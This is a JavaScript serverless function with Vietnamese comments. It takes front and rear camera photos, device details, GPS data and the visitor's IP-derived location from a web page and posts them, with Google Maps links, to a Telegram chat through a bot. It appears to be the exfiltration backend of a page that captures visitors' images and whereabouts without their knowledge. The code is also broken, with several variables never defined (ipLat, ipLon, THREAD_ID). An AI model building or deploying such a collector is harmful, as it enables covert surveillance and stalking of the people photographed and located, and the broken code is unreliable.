// api/tele-proxy.js
export const config = { runtime: "edge" };

export default async function handler(req) {
  const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  if (req.method !== "POST")
    return new Response("Method Not Allowed", { status: 405 });

  try {
    // 1. LẤY THÔNG TIN IP & ĐỊA CHỈ TỪ SERVER
    const userIP =
      req.headers.get("x-forwarded-for")?.split(",")[0] || "Unknown";
    const geoRes = await fetch(`https://freeipapi.com/api/json/${userIP}`);
    const geo = await geoRes.json();

    // 2. NHẬN DỮ LIỆU TỪ CLIENT
    const contentType = req.headers.get("content-type") || "";
    let clientData = {};
    let formData = null;
    let gpsLat = 0;
    let gpsLon = 0;
    if (contentType.includes("multipart/form-data")) {
      formData = await req.formData();
      clientData = JSON.parse(formData.get("clientInfo") || "{}");
    } else {
      clientData = await req.json();
    }

    // 3. KIỂM TRA ĐIỀU KIỆN ẢNH (BẮT BUỘC PHẢI CÓ ẢNH MỚI GỬI)
    const hasFront = formData && formData.has("front");
    const hasBack = formData && formData.has("back");

    // Nếu KHÔNG có cả ảnh trước lẫn ảnh sau -> Bỏ qua, không gửi gì lên Telegram
    if (!hasFront && !hasBack) {
      return new Response(
        JSON.stringify({
          success: false,
          message: "No photo captured, skipped sending.",
        }),
        {
          status: 200,
          headers: { "Content-Type": "application/json" },
        },
      );
    }
    const finalLat = gpsLat !== 0 ? gpsLat : ipLat;
    const finalLon = gpsLon !== 0 ? gpsLon : ipLon;
    const lat = finalLat || 0;
    const lon = finalLon || 0;
    
    const address = `${geo.cityName || "Unknown"}, ${geo.regionName || "Unknown"}, ${geo.countryName || "Unknown"}`;

    const googleMapsLink = `https://www.google.com/maps?q=${lat},${lon}`;
    const googleMapsShort = `https://maps.google.com/?q=${lat},${lon}`;
    const googleMapsEmbed = `https://www.google.com/maps/embed?pb=!1m14!1m12!1m3!1d1000!2d${lon}!3d${lat}!2m3!1f0!2f0!3f0!3m2!1i1024!2i768!4f13.1!5e0!3m2!1svi!2s!4v${Date.now()}`;

    const finalCaption = `
📡 [THÔNG TIN TRUY CẬP & VIDEO XÁC THỰC]

🕒 Thời gian: ${clientData.time || new Date().toLocaleString("vi-VN")}
📱 Thiết bị: ${clientData.device || "Unknown"}
🖥️ Hệ điều hành: ${clientData.os || "Unknown"}
🌍 IP dân cư: ${userIP}
🏢 ISP: ${geo.asName || "VNNIC"}
🏙️ Địa chỉ: ${address}

📍 Vĩ độ (GPS): ${gpsLat !== 0 ? gpsLat : 'Không có'}
📍 Kinh độ (GPS): ${gpsLon !== 0 ? gpsLon : 'Không có'}
📍 Vĩ độ (IP): ${ipLat || 0}
📍 Kinh độ (IP): ${ipLon || 0}
📍 Vĩ độ (Sử dụng): ${lat}
📍 Kinh độ (Sử dụng): ${lon}
🎯 Độ chính xác GPS: ${clientData.accuracy || 'Không có'}m

🗺️ Google Maps: ${googleMapsLink}
📍 Google Maps (Short): ${googleMapsShort}
📌 Google Maps Embed: ${googleMapsEmbed}

🎙️ Microphone: ${clientData.microphone || '❌ Không có quyền'}
🎥 Video trước: ${hasFront ? '✅ Có' : '❌ Không'}
🎥 Video sau: ${hasBack ? '✅ Có' : '❌ Không'}

⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.
`.trim();

    // 5. GỬI ĐẾN TELEGRAM (Gửi Album ảnh kèm caption)
    const teleForm = new FormData();
    teleForm.append("chat_id", CHAT_ID);

    const media = [];

    if (hasFront) {
      media.push({
        type: "photo",
        media: "attach://front",
        caption: finalCaption,
      });
      teleForm.append("front", formData.get("front"));
    }

    if (hasBack) {
      // Nếu có ảnh trước rồi thì ảnh sau không cần gắn lại caption nữa
      media.push({
        type: "photo",
        media: "attach://back",
        caption: !hasFront ? finalCaption : undefined,
      });
      teleForm.append("back", formData.get("back"));
    }
    teleForm.append("chat_id", CHAT_ID);
    teleForm.append("message_thread_id", String(THREAD_ID));
    teleForm.append("media", JSON.stringify(media));

    const res = await fetch(
      `https://api.telegram.org/bot${TOKEN}/sendMediaGroup`,
      {
        method: "POST",
        body: teleForm,
      },
    );

    return new Response(await res.text(), { status: 200 });
  } catch (err) {
    return new Response(JSON.stringify({ error: err.message }), {
      status: 500,
    });
  }
}
